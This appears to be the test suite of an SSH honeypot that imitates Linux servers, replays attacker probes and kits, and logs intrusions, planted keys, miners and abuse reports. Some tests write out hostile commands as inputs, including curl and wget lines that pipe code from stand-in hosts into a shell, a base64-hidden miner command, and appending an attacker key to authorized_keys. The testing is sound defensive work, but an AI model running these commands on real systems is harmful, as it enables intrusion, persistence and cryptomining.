"""The exams and scripts of real attackers, again and again. See attacks.py."""
import asyncio
import base64
import hashlib
import io
import random
import re
import tarfile
import time
import unittest

import asyncssh

import kit
from attacks import BROKEN, CHAIN, CHAIN2, EXAM, EXAM2, HIDDEN_USER, KEY, QUESTIONS, TOOLS, UNPACK
from helper import Lab, say, sit, worked
from room22 import export, ring, shell, stubs, why
from room22.explain import explain
from room22.families import families, visits
from room22.room import NEEDS_STDIN
from room22.shell import SessionOver
from room22.system import filesystems

ROLES = 'files', 'web', 'db', 'corp', 'build', 'gpu'


def left(sh, line, **kw):
    """The answer, and what was written in the log."""
    sh.log = []
    sh.event = lambda kind, /, **d: sh.log.append((kind, d))
    return say(sh, line, **kw)


class Exams(unittest.TestCase):
    def test_the_first_exam(self):
        """All answers are there, and no two of them disagree."""
        for role in ROLES:
            with self.subTest(role):
                self.exam(role)

    def exam(self, role):
        sh, said, codes = sit(role), {}, {}
        out = say(sh, EXAM.removesuffix('exit 0'))
        for n, text, code in re.findall(r'__SSHB_(\d+)__\n(.*?)\n__SSHE_\1_(\d+)__', out, re.S):
            said[QUESTIONS[int(n)]], codes[int(n)] = text.rstrip('\n'), int(code)
        self.assertEqual(len(said), len(QUESTIONS), out[-500:])
        debian = sh.world.system.family == 'debian'
        self.assertEqual([n for n, c in codes.items() if c], [] if debian else [13])
        one = said.__getitem__
        self.assertEqual(one('uname -r'), one('cat /proc/sys/kernel/osrelease'))
        self.assertIn(' ' + one('uname -r') + ' ', one('uname -a'))
        self.assertIn('version ' + one('uname -r') + ' ', one('cat /proc/version'))
        self.assertEqual(one('hostname'), one('cat /proc/sys/kernel/hostname'))
        self.assertEqual(one('cat /proc/cpuinfo').count('processor\t:'), int(one("grep -c '^processor' /proc/cpuinfo")))
        self.assertEqual(len(one('cat /proc/meminfo')) + 1, int(one('wc -c < /proc/meminfo')))
        self.assertGreater(int(one('stat -c %s /bin/ls')), 90000)
        size = say(sh, 'ls -lL /bin/ls').split()[4]
        self.assertEqual((one('stat -c %s /bin/ls'), size) if one('ls -l /bin/ls')[0] == '-' else (size, size), (size, size))
        self.assertEqual(one('head -n 1 /proc/self/status'), 'Name:\thead')
        self.assertEqual(one('cat /proc/1/comm 2>&1'), 'systemd')
        self.assertTrue(one('ls -ld /proc/1/exe 2>&1').endswith('/systemd'))
        self.assertTrue(one('ls -ld /proc/self/exe 2>&1 || true').endswith('/ls'))
        self.assertRegex(one('cat /proc/sys/kernel/random/boot_id 2>&1'), r'^[0-9a-f]{8}-[0-9a-f]{4}-4')
        self.assertLess(abs(int(one('date +%s')) - time.time()), 90)
        self.assertEqual(one('test -d /run/systemd/system && echo yes || echo no'), 'yes')
        self.assertLess(abs(float(one('cat /proc/loadavg').split()[0]) - float(one('uptime').split('average: ')[1].split(',')[0])), .5)
        days = int((re.search(r'up (\d+) day', one('uptime')) or [0, 0])[1])
        self.assertEqual(days, int(float(one('cat /proc/uptime').split()[0]) // 86400))
        self.assertNotIn('not found', out)

    def test_the_second_exam(self):
        for role in ROLES:
            with self.subTest(role):
                sh = sit(role)
                out = say(sh, EXAM2)
                a = dict(re.findall(r'^(\w+)=(.*)$', out, re.M))
                self.assertEqual((a['P1'], a['U'], a['H'], a['DOCK'], a['HPDIR'], a['WHO']), ('systemd', a['PV'], a['H2'], '0', '0', '0'))
                self.assertTrue(a['P1X'].endswith('/systemd'))
                self.assertGreaterEqual(int(a['TOPD']), 3)                    # two pages, three seconds: the clock knows
                self.assertLess(int(a['TOPD']), 6)
                self.assertRegex(a['TOP'], r'^top - \d\d:\d\d:\d\d up ')
                self.assertGreaterEqual(int(a['REALUSR']), int(a['HOMES']))
                self.assertGreater(int(a['TASKS']), 60)
                self.assertGreater(int(a['AUTHSZ']), 500)
                self.assertGreater(int(a['AUTHSSH']), 0)
                self.assertRegex(a['CG'], r'^(0::/|\d+:\w)')
                times = re.findall(r'^T:(.+)=(\d+)$', out, re.M)
                self.assertLess(abs(len(times) - int(a['TASKS'])), 8)
                self.assertGreater(int(dict(times)['systemd']), 0)

    def test_tools(self):
        sh = sit('gpu')
        out = say(sh, TOOLS)
        self.assertTrue(out.rstrip().endswith('TEND'))
        here = dict(re.findall(r'^T:([\w-]+)=(\S+)$', out, re.M))
        for name in ('wget', 'curl', 'busybox', 'sh', 'bash', 'dash', 'python3', 'perl', 'crontab', 'sudo', 'getcap'):
            self.assertIn(name, here)
        for name in ('ubus', 'uclient-fetch', 'fetch', 'ash', 'ksh'):         # no Ubuntu has these: "yes" to all is an answer too
            self.assertNotIn(name, here)
        self.assertEqual(out.count('\nW:'), 4)
        self.assertGreater(len(re.search(r'^BB:(.*)$', out, re.M)[1].split()), 150)
        for path in re.findall(r'^P:(\S+)$', out, re.M):
            self.assertIsNotNone(sh.layer.get(path, '/'))


class Chains(unittest.TestCase):
    def test_broken_lines(self):
        """Nothing of it may be our mistake, and every one gets an answer."""
        for line in BROKEN:
            with self.subTest(line):
                sh = sit('gpu')
                try:
                    say(sh, line)
                except (SessionOver, shell.Leave):
                    pass
                except shell.Incomplete:
                    self.assertFalse(shell.finished(line))
                except shell.ShellSyntax as e:
                    self.assertIn('syntax error', str(e))
                explain(line)

    def test_explained(self):
        events, t = [], time.time()
        for i, lines in enumerate((CHAIN, [EXAM], [EXAM2], [TOOLS], [HIDDEN_USER], [UNPACK], BROKEN)):
            events.append({'t': t, 'ev': 'login', 'id': '%010x' % i, 'ip': '192.0.2.%d' % i, 'ok': True, 'user': 'root', 'password': 'x'})
            events += [{'t': t, 'ev': 'command', 'id': '%010x' % i, 'ip': '192.0.2.%d' % i, 'text': l} for l in lines]
        self.assertEqual(sum(f['visits'] for f in families(visits(events))), 7)
        self.assertIn('T1497', str(explain(EXAM2)))                          # they look if this is a trap
        self.assertIn('T1098', str(explain(HIDDEN_USER)))                    # and plant a key

    def test_a_hidden_user(self):
        sh = sit('files')                                                    # the front door of this company: "lockr" is there
        out = left(sh, HIDDEN_USER)
        self.assertEqual(out.strip(), '1')
        self.assertIn('/home/root.', say(sh, 'getent passwd root.'))
        self.assertIn('NOPASSWD', say(sh, 'cat /etc/sudoers.d/rootdot'))
        self.assertIn('not permitted', say(sh, 'echo x > /home/root./.ssh/authorized_keys'))      # they locked it
        self.assertIn('a', say(sh, 'lsattr /home/root./.ssh/authorized_keys').split()[0])
        self.assertEqual([d for k, d in sh.log if k == 'unknown'], [])

    def test_background(self):
        """A job for later is seen at once, and it never stops the line itself."""
        sh = sit('gpu')
        self.assertEqual(say(sh, '(sleep 8m; echo late > /tmp/late) & echo now').strip(), 'now')
        self.assertEqual(say(sh, 'cat /tmp/late').strip(), 'late')
        self.assertEqual(say(sh, 'while true; do echo x >> /tmp/n; sleep 60; done & sleep 1; wc -l < /tmp/n').strip(), '1')
        began = worked()
        self.assertEqual(left(sh, 'for i in 1 2 3 4 5 6; do (while :; do a=$((a+1)); done) & done; for i in $(seq 9); do (for ((;;)); do :; done) & done; echo ok').strip(), 'ok')
        self.assertLess(worked() - began, 4)
        self.assertIn('limit', [k for k, _ in sh.log])
        self.assertEqual(say(sh, 'id -u').strip(), '0')

    def test_a_pipe_into_a_shell(self):
        """wget -O- ... | sh: we do not know the script, but it must not be a program."""
        for line in ('wget -O- http://198.51.100.7/a | sh', 'curl -s http://198.51.100.7/run | bash', 'bash <(curl -s http://198.51.100.7/z)', 'eval "$(curl -fsSL http://198.51.100.7/z)"', 'curl -s http://198.51.100.7/z | sudo bash -s arg'):
            sh = sit('gpu')
            out = left(sh, line)
            self.assertNotIn('ELF', out + line)
            self.assertNotIn('syntax error', out)
            self.assertIn('url', [k for k, _ in sh.log])
        self.assertIn('timed out', say(sit('gpu'), 'curl ipinfo.io/org'))     # we were not told our address: no crash, no lie

    def test_clues(self):
        """Where the money goes: also when it is hidden, but never the pool of an enemy."""
        inner = './m -o stratum+tcp://pool.test.example:3333 -u wallet\n'
        twice = base64.b64encode(('echo %s|base64 -d|sh' % base64.b64encode(inner.encode()).decode()).encode()).decode()
        sh = sit('gpu')
        left(sh, 'echo "%s" > /tmp/.n' % twice)
        self.assertEqual([d['pools'] for k, d in sh.log if k == 'clue'], [['pool.test.example:3333']])
        left(sh, 'echo "ps aux | grep -v grep | grep enemy.example.net:4444 | awk \'{print \\$2}\' | xargs kill -9" > /tmp/clean.sh')
        self.assertEqual([d for k, d in sh.log if k == 'clue'], [])
        left(sh, "echo 'my $servidor=\"irc.test.example:443\" unless $servidor; # a chat bot in Perl' > /tmp/b.pl")
        self.assertEqual([d.get('chat') for k, d in sh.log if k == 'clue'], [['irc.test.example:443']])

    def test_every_stand_in(self):
        """The commands that only do as if: none of them may crash, and each one is in the list of gaps."""
        for role in ('gpu', 'corp'):
            for name in {**stubs.RUN, **stubs.SILENT, **stubs.SAY}:
                for rest in ('', ' --help', ' --version', ' -x', ' /etc/passwd', ' 1', ' -a / x', ' -c 1 id', ' /nope /nope2'):
                    sh = sit(role)
                    try:
                        out = say(sh, name + rest)
                    except (SessionOver, shell.Leave):
                        continue
                    self.assertNotIn('Traceback', out)
        sh = sit('gpu')
        self.assertEqual(left(sh, 'taskset -c 0 echo a; nice -n 5 echo b; ionice -c3 echo c; flock -n /tmp/l echo d; chrt -f 9 echo e; runuser -u deploy -- id -un; unshare -r echo g; setarch x86_64 echo h').split(), 'a b c d e deploy g h'.split())
        left(sh, 'lshw; strip /bin/ls; ls -Z --context /tmp')
        self.assertIn(('lshw', 'only pretends'), [(d['name'], d['what']) for k, d in sh.log if k == 'gap'])
        self.assertIn('nosuch: command not found', say(sh, 'nosuch'))         # the real "no" stays a no

    def test_disk(self):
        """What df says, what ls says and what a visitor wrote agree."""
        sh = sit('gpu')
        used = lambda: int(say(sh, 'df -k / | tail -1').split()[2])
        before = used()
        say(sh, 'fallocate -l 1G /a; dd if=/dev/zero of=/tmp/b bs=1M count=100 2> /dev/null')
        self.assertEqual(used() - before, 1124 * 1024)
        self.assertEqual(say(sh, 'stat -c %s /a; wc -c < /tmp/b').split(), [str(1 << 30), str(100 << 20)])
        say(sh, 'rm /a /tmp/b')
        self.assertEqual(used(), before)
        self.assertIn('No space left', say(sh, 'fallocate -l 5T /a'))
        for _ in range(30):                                                  # much more than we remember
            say(sh, 'head -c 60000 /dev/urandom > /tmp/r$RANDOM')
        self.assertNotIn('No space', say(sh, 'echo still fine > /tmp/z; cat /tmp/z'))
        self.assertLess(sh.layer.purse.bytes, 700 * 1024)
        self.assertEqual({r[4] for r in filesystems(sh)} >= {'/', '/data'}, True)


class Doors(unittest.IsolatedAsyncioTestCase):
    async def test_the_gang(self):
        """The whole chain, one connection for each step. The new password counts for everybody."""
        async with Lab(front='gpu') as lab:
            asyncio.get_running_loop().set_debug(False)                      # ten times faster
            c = await lab.login('root', '123456', ip='127.0.0.5')
            outs = [await c.run(line.replace('%s', 'Tst7newpass') if 'chpasswd' in line else line) for line in CHAIN]
            self.assertIn(KEY.split()[2], (await c.run('cat ~/.ssh/authorized_keys')).stdout)
            self.assertEqual([o.stderr for o in outs[:4]], [''] * 4)
            self.assertEqual(outs[13].stderr, 'TERM environment variable not set.\n')
            c.close()
            with self.assertRaises(AssertionError):                          # the old one is dead, for everybody
                await lab.login('root', '123456', ip='127.0.0.6')
            self.assertEqual({e.get('no') for e in lab.events('login') if e['ip'] == '127.0.0.6'}, {'changed'})
            c = await lab.login('root', 'Tst7newpass', ip='127.0.0.7')
            self.assertEqual((await c.run('useradd bob; echo bob:Tst8newpass | chpasswd')).stderr, '')      # without a home
            c.close()
            c = await lab.login('bob', 'Tst8newpass', ip='127.0.0.8')
            r = await c.run('pwd')
            self.assertEqual((r.stdout, r.stderr), ('/\n', 'Could not chdir to home directory /home/bob: No such file or directory\n'))
            c.close()

    async def test_a_kit_to_the_end(self):
        """SFTP, a long wait, and all stages: the scanner, the miner, the chat with its boss, and cron."""
        raw = kit.kit(5_000_000)
        async with Lab(front='gpu') as lab:
            asyncio.get_running_loop().set_debug(False)
            c = await lab.login()
            async with c.start_sftp_client() as sftp:
                async with sftp.open('/tmp/dota3.tar.gz', 'wb') as f:
                    await f.write(raw)
                self.assertEqual((await sftp.stat('/tmp/dota3.tar.gz')).size, len(raw))
                free = (await sftp.statvfs('/tmp')).bavail * 4
            self.assertLess(abs(free - int((await c.run('df -k /tmp | tail -1')).stdout.split()[3])), 8)
            self.assertEqual((await c.run('md5sum < /tmp/dota3.tar.gz')).stdout.split()[0], hashlib.md5(raw).hexdigest())
            await c.run("printf '%s\\n' root > /tmp/up.txt; echo {} | base64 -d | bash".format(base64.b64encode(UNPACK.encode()).decode()))
            self.assertIn('kswapd0', (await c.run('ls /tmp/.X291-unix/.rsync/a; ps aux')).stdout)
            c.close()
            await asyncio.sleep(.2)
            kinds = [e['ev'] for e in lab.events()]
            for kind in ('upload', 'inside', 'tool', 'cron', 'clue'):
                self.assertIn(kind, kinds)
            self.assertEqual([e for e in lab.events() if e['ev'] in ('bug', 'unknown')], [])
            self.assertEqual({e['what'] for e in lab.events('tool')}, {'scanner', 'miner'})

    async def test_bigger_than_we_keep(self):
        """A file of 20 MB is counted and hashed, and its start can be opened. A pipe into tar works too."""
        noise, out = random.Random(1), io.BytesIO()
        with tarfile.open(fileobj=out, mode='w') as t:
            for name, data in (('k/run.sh', b'#!/bin/sh\necho started\n'), ('k/one', b'\x7fELF' + noise.randbytes(10_000_000)), ('k/two', noise.randbytes(10_000_000)), ('k/three', b'x')):
                i = tarfile.TarInfo(name)
                i.size, i.mode = len(data), 0o755
                t.addfile(i, io.BytesIO(data))
        raw = out.getvalue()
        async with Lab(front='gpu') as lab:
            asyncio.get_running_loop().set_debug(False)
            c = await lab.login()
            async with c.start_sftp_client() as sftp:
                async with sftp.open('/tmp/big.tar', 'wb') as f:
                    await f.write(raw)
            r = await c.run('ls -l /tmp/big.tar; cd /tmp && tar xvf big.tar && stat -c %s k/two && ./k/run.sh')
            self.assertEqual((r.stderr, r.stdout.split()[4], r.stdout.split()[-2:]), ('', str(len(raw)), ['10000000', 'started']))
            small = kit.kit(3_000_000)
            r = await c.run('tar xzf - -C /var/tmp; ls /var/tmp/.rsync', input=small, encoding=None)
            self.assertEqual((r.stderr, r.stdout.split()), (b'', [b'a', b'c', b'init', b'initall']))
            data = noise.randbytes(700_000)
            r = await c.run('base64 -d > /tmp/bin; ls -l /tmp/bin', input=base64.encodebytes(data).decode())
            self.assertEqual(r.stdout.split()[4], '700000')
            self.assertEqual((await c.run('md5sum /tmp/bin')).stdout.split()[0], hashlib.md5(data).hexdigest())
            c.close()
            await asyncio.sleep(.2)
            self.assertEqual(lab.events('upload')[0]['sha256'], hashlib.sha256(raw).hexdigest())
            self.assertTrue(lab.events('inside')[0]['part'])
            self.assertEqual(lab.events('bug') + lab.events('limit'), [])

    async def test_nobody_can_shut_the_door(self):
        """One attacker changes many passwords: only the first few count for the others."""
        async with Lab(front='gpu') as lab:
            c = await lab.login('root', '123456', ip='127.0.0.5')
            for i in range(12):
                await c.run('useradd -m u%d; echo "u%d:Pw%d" | chpasswd' % (i, i, i))
            for i in range(9):
                await c.run('echo "root:Secret%dnew" | chpasswd' % i)
            await c.run('userdel -r ubuntu; passwd -l admin')
            c.close()
            rows = lab.events('password')
            self.assertTrue(any(e.get('all') for e in rows) and any(e.get('all') is False for e in rows))
            again = await lab.login('admin', 'admin', ip='127.0.0.77')       # another attacker still finds a way in
            self.assertEqual((await again.run('id -un')).stdout, 'admin\n')
            again.close()


class Waiting(unittest.TestCase):
    def test_who_reads_the_visitor(self):
        """After a pipe nobody reads the visitor: a real server answers at once, and so do we."""
        for line in ('cat > /tmp/x', 'cat', 'sh', 'bash -s arg', 'cd /tmp && cat > a', 'tee /tmp/x', 'dd of=/tmp/x', 'base64 -d > /tmp/b', 'tar xzf - -C /tmp', 'tar xz', 'chpasswd', 'passwd root', 'crontab -', 'sudo sh -s', '(cat > /tmp/x)', 'mkdir -p a; cat >> a/b', 'test -d /x || cat > /x'):
            self.assertTrue(NEEDS_STDIN.search(line), line)
        for line in CHAIN + [CHAIN2, UNPACK, EXAM, EXAM2, TOOLS, HIDDEN_USER, 'echo x | base64 -d | bash', 'tar -xzf /tmp/x.tgz', 'tar xf dota3.tar.gz', 'curl http://x/a | sh', 'cat x | sh', 'crontab -l', 'tar czf - /etc | wc -c', 'dd if=/dev/zero of=/x', 'wget -O- x | sudo bash']:
            self.assertFalse(NEEDS_STDIN.search(line), line)


class Reports(unittest.TestCase):
    def visit(self, id_, *more, ip='198.18.7.9', ok=True, close=None, **login):
        e = [{'ev': 'knock', 'client': 'x', 'hassh': 'h'}, {'ev': 'login', 'ok': ok, 'user': 'root', 'password': 'x', **login}, *more, {'ev': 'close', 'seconds': 9, 'commands': 1, 'tries': 1, 'why': 'done', **(close or {})}]
        return [{'t': 1000 + i * .5 + x.pop('at', 0), 'id': id_, 'ip': ip, **x} for i, x in enumerate(map(dict, e))]

    def judged(self, *more, **kw):
        all_ = self.visit('a' * 10, *more, **kw)
        v = visits(all_)[0]
        return why.judge(v, all_, why.collections.Counter([why.last_line(v)]))[:2]

    def test_why(self):
        line = lambda text, **kw: {'ev': 'command', 'text': text, 'n': 1, **kw}
        self.assertEqual(self.judged(ok=False, no='strong'), ('auth-mismatch', 'sure'))
        self.assertEqual(self.judged(ok=False, no='changed'), ('ring-conflict', 'sure'))
        self.assertEqual(self.judged(line('id'), close={'why': 'thrown out by another attacker'}), ('ring-conflict', 'sure'))
        self.assertEqual(self.judged(line('nosuch -x'), {'ev': 'unknown', 'name': 'nosuch'}), ('missing-command', 'likely'))
        self.assertEqual(self.judged(line('sleep 60'), close={'busy': True, 'at': 20, 'why': 'hung up'}), ('bot-timeout', 'sure'))
        self.assertEqual(self.judged(line(EXAM)), ('probe-exit', 'likely'))
        self.assertEqual(self.judged(line(EXAM.replace('cowrie', 'x').replace('honeypot', 'x'))), ('probe-exit', 'guess'))        # an exam is not a proof
        self.assertEqual(self.judged(line('x'), {'ev': 'limit', 'why': 'took too long'}, close={'why': 'limit'}), ('our-limit', 'sure'))
        self.assertEqual(self.judged(line('x'), {'ev': 'limit', 'why': 'background: too many steps'}), ('finished', 'likely'))
        self.assertEqual(self.judged({'ev': 'upload', 'name': 'k', 'size': 9, 'cut': True, 'path': '/k', 'sha256': 'x'}), ('upload-cut', 'sure'))
        self.assertEqual(self.judged(line('id'), close={'why': 'idle'}), ('idle', 'sure'))

    def test_gaps(self):
        e = self.visit('a' * 10, {'ev': 'unknown', 'name': 'nosuch'}, {'ev': 'gap', 'name': 'ls', 'what': 'option', 'how': '-Z'}, {'ev': 'unknown', 'name': 'lsblk'}) + self.visit('b' * 10, {'ev': 'gap', 'name': 'ls', 'what': 'option', 'how': '-Z'}, ip='198.18.7.8')
        rows = why.missing(e)
        self.assertEqual([r[:4] for r in rows], [('option ignored', 'ls -Z', 2, 2), ('no such command', 'nosuch', 1, 1), ('no such command', 'lsblk', 1, 1)])
        self.assertEqual([r[5] for r in rows], [False, False, True])

    def test_lists_for_others(self):
        """Weak proof, old addresses, Tor and addresses we listed before stay home."""
        plant = {'ev': 'command', 'text': 'echo "%s" >> ~/.ssh/authorized_keys' % KEY, 'n': 1}, {'ev': 'key', 'kind': 'ssh-rsa', 'print': 'f' * 32, 'note': 'x'}, {'ev': 'upload', 'how': 'sftp', 'path': '/k', 'name': 'k', 'size': 9, 'sha256': 'e' * 64, 'kind': 'program'}
        e = self.visit('a' * 10, *plant) + self.visit('b' * 10, *plant, ip='198.18.7.8') + self.visit('c' * 10, {'ev': 'command', 'text': 'id', 'n': 1}, ip='198.18.7.7')
        held = {}
        rows = list(export.abuse_rows(e, held=held))
        self.assertEqual({r[0] for r in rows}, {'198.18.7.9', '198.18.7.8'})
        self.assertRegex(rows[0][3], r'\(confidence \d+/100\)$')
        self.assertEqual(list(held), ['too little proof'])
        self.assertEqual([r[0] for r in export.abuse_rows(e, tor={'198.18.7.8'}, held=held)], ['198.18.7.9'])
        self.assertEqual([r[0] for r in export.abuse_rows(e, listed={'198.18.7.9': 900}, held=held)], ['198.18.7.8'])
        self.assertEqual(list(export.abuse_rows(e, now=1000 + 9 * 86400, held=held)), [])
        e += self.visit('d' * 10, {'ev': 'url', 'url': 'https://github.com/a/b', 'tool': 'git'}, {'ev': 'url', 'url': 'http://198.18.0.9/x', 'tool': 'wget'}, {'ev': 'clue', 'path': '/c', 'pools': ['pool.test.example:3333']})
        found = {(k, v): sure for k, v, sure, *_ in export.ioc_rows(e, own={'198.18.7.8'})}
        self.assertEqual((found['sha256', 'e' * 64], found['url', 'https://github.com/a/b'], found['mining pool', 'pool.test.example:3333']), (90, 10, 80))

    def test_points(self):
        fight = lambda **kw: {'t': 1000, 'by': '198.18.7.9', 'of': '203.0.113.5', 'what': ['program', 'key'], 'held': 5000, 'belt': True, **kw}
        self.assertEqual(ring.points(fight()), (10, ''))
        self.assertEqual(ring.points(fight(of='198.18.200.1'))[0], 0)                               # one block of rented servers
        self.assertEqual(ring.points(fight(t=2000), [fight()])[0], 0)                               # the same two again
        self.assertEqual(ring.points(fight(), person=False, others=3), (5, 'a blind sweep'))
        self.assertEqual(ring.points(fight(), person=True, others=3), (10, ''))
        self.assertEqual(ring.points(fight(held=5), person=False, others=3)[0], 2)


if __name__ == '__main__':
    unittest.main()
